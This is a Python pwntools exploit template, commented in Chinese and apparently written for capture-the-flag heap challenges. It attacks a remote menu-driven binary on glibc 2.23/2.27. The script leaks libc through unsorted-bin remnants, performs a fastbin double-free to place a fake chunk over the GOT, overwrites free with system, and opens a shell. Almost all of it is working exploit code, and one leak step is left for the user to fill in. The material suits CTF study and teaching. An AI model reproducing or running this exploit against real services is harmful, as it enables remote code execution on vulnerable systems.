from pwn import *

# 适用：glibc 2.23/2.27（无 tcache）fastbin dup 题 —— double free 后 malloc 返回 GOT 前的假块，改写 GOT 拿 shell
# 前提：No PIE + Partial RELRO（GOT 可写、地址固定）、能泄 libc
# 假块地址用 找假块地址_脚本.py 求：--req 0x50 --target <GOT项地址>
context(arch='amd64', os='linux', log_level='info')

HOST = 'HOST'
PORT = 9999
REQ = 0x50               # 目标 fastbin 档的请求大小（chunk = REQ+0x10 = 0x60，fastbin idx 4）
FAKE = 0x601ffa          # 假块头：要求 *(FAKE+8) 低字节落在 [0x60,0x70)
GOT_FREE = 0x602018      # 要改写的 GOT 项（按题改）
LEAK_OFF = 0x3c4b78      # libc 2.23：main_arena+0x58
SYSTEM_OFF = 0x45390     # libc 2.23：system

p = remote(HOST, PORT)


def add(size, data):
    p.sendlineafter(b'choice', b'1')
    p.sendlineafter(b'size', str(size).encode())
    p.sendafter(b'name', data)
    p.recvuntil(b'Successful')


def delete(idx, wait=True):
    p.sendlineafter(b'choice', b'3')
    p.sendlineafter(b'index', str(idx).encode())
    if wait:
        p.recvuntil(b'Successful')


# ① 泄 libc：大块 free 进 unsorted bin，再用不同尺寸 split，读残留 fd/bk
add(0x412, b'A')          # 0：chunk 0x420
add(0x412, b'B')          # 1：占位，防止和 top 合并
delete(0)
add(0x3e8, b'A' * 8)      # 2：从 0x420 切 0x400，只写 8 字节 → 后面残留 arena 指针
# raw = visit(2) 读回的 name 数据（按题补）
leak = u64(raw[-6:].ljust(8, b'\x00'))
libc = leak - LEAK_OFF
assert libc & 0xfff == 0, 'libc 版本/偏移不对'
system = libc + SYSTEM_OFF

# ② fastbin dup：free(A);free(B);free(A) 绕过 fasttop，造环 A->B->A
add(REQ, b'A')            # 3
add(REQ, b'B')            # 4：必须同尺寸，同在 idx=(chunk>>4)-2 档
delete(3); delete(4); delete(3)
add(REQ, p64(FAKE))       # 5：弹 A，改 A->fd = 假块
add(REQ, b'A')            # 6：弹 B
add(REQ, b'A')            # 7：弹 A，链表头变成假块
# 第 4 次 malloc 返回 FAKE+0x10；填充 = GOT项地址 - (FAKE + 0x10)
add(REQ, b'A' * (GOT_FREE - FAKE - 0x10) + p64(system))

# ③ 触发：free("/bin/sh")，此时 free 已是 system
add(8, b'/bin/sh\x00')
delete(9, wait=False)     # 最后一次不要等回复（要进 shell 了）

p.interactive()
